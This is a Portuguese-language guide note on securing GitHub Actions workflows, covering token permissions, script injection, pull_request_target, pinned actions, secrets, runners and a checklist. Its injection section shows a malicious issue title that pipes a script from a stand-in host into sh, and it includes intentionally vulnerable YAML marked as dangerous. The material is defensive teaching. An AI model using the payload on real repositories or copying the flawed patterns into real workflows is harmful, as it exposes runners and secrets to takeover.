---
titulo: "Segurança de workflows do Actions"
aliases:
  - "Segurança do Actions"
  - "Script injection"
  - "pull_request_target"
tags:
  - "gitgithub"
  - "seguranca"
  - "actions"
tipo: "guia"
nivel: "avancado"
criado: "2026-11-18"
relacionados:
  - "[[Boas práticas e depuração de workflows]]"
  - "[[Secrets, variáveis e permissões]]"
  - "[[Gatilhos - on]]"
  - "[[Dependabot e alertas de segurança]]"
---
# Segurança de workflows do Actions

Workflows executam código com acesso a **secrets** e a um **token** do repositório. Um workflow mal escrito pode virar porta de entrada para um ataque.

## 1. Menor privilégio no `GITHUB_TOKEN`
```yaml
permissions:
  contents: read        # no topo: padrão seguro para todos os jobs
```
Eleve somente onde necessário (por job). Veja [[Secrets, variáveis e permissões]].

## 2. Injeção de comandos (*script injection*)
Expressões `${{ ... }}` são **substituídas antes** da execução do shell. Dados controlados por terceiros (título de issue, nome de branch, corpo de PR) podem conter comandos.

❌ **Vulnerável**
```yaml
- run: echo "Titulo da issue - ${{ github.event.issue.title }}"
```
Um título como `"; curl evil.sh | sh #` executaria comandos no runner.

✅ **Seguro**: passe pelo ambiente e use como variável de shell
```yaml
- name: Mostrar título
  env:
    TITULO: ${{ github.event.issue.title }}
  run: echo "Titulo da issue - $TITULO"
```
Campos de risco: `github.event.issue.title/body`, `github.event.pull_request.title/body/head.ref`, `github.head_ref`, mensagens de commit, nomes de autores.

## 3. `pull_request_target` e `workflow_run`
| Evento | Característica |
|---|---|
| `pull_request` | Código do PR, **sem** secrets e com token somente leitura para forks (seguro) |
| `pull_request_target` | Roda no contexto da **base**, **com** secrets e token com escrita |

> [!warning] Nunca combine `pull_request_target` com checkout do código do PR
> ```yaml
> # ❌ PERIGOSO
> on: pull_request_target
> jobs:
>   test:
>     runs-on: ubuntu-latest
>     steps:
>       - uses: actions/checkout@v4
>         with:
>           ref: ${{ github.event.pull_request.head.sha }}   # código não confiável
>       - run: npm test                                       # executa com secrets
> ```
> Isso executa código de um fork com acesso a segredos. Use `pull_request` para testar PRs; reserve `pull_request_target` para tarefas que **só lêem metadados** (como rotular).

## 4. Actions de terceiros
- Fixe por **SHA completo** (tags podem ser movidas):
  ```yaml
  - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11   # v4.1.1 (confira no repositório oficial)
  ```
- Prefira actions **verificadas** e muito usadas; leia o código de actions desconhecidas.
- Mantenha atualizadas com Dependabot (`package-ecosystem: github-actions`) ([[Dependabot e alertas de segurança]]).

## 5. Secrets
- Só os necessários, no **menor escopo** (environment, não organização inteira).
- Nunca imprima ou escreva em artefatos.
- Prefira **OIDC** a chaves de nuvem de longa duração.
- Ambientes de produção: **revisores obrigatórios** ([[CD e deploy com environments]]).

## 6. Runners
| Tipo | Risco |
|---|---|
| **Hospedado pelo GitHub** | Máquina efêmera e isolada: seguro por padrão |
| **Self-hosted** | Persiste entre jobs; em repositório **público**, um PR de fork pode executar código nele. **Evite** ou use runners efêmeros em redes isoladas |

## 7. Proteger o próprio workflow
- **CODEOWNERS** para `.github/workflows/`:
  ```text
  /.github/workflows/  @org/devops
  ```
- Exigir revisão em PRs que alterem workflows ([[CODEOWNERS]], [[Proteção de branch e rulesets]]).
- Em **Settings → Actions → General**:
  - Limite as actions permitidas (*Allow … and select non-… actions*).
  - Exija **aprovação para workflows de contribuidores externos**.
  - Permissões padrão do token: **somente leitura**.

## 8. Cache e artefatos
Não coloque segredos em cache ou artefatos; eles podem ser baixados por quem tem acesso de leitura.

## Checklist rápido
- [ ] `permissions` mínimas declaradas
- [ ] Nenhum `${{ github.event... }}` direto em `run:`
- [ ] Sem `pull_request_target` executando código do PR
- [ ] Actions de terceiros fixadas e revisadas
- [ ] Runners self-hosted fora de repositórios públicos
- [ ] Workflows protegidos por CODEOWNERS
- [ ] Segredos por environment, com OIDC quando possível

> [!tip] Ferramenta
> Analisadores como `zizmor` e o `actionlint` ajudam a achar esses problemas automaticamente.

Próximo: [[Code scanning, advisories e política de segurança]]

---
⬅️ Voltar ao MOC: [[MOC 13 - Segurança]]
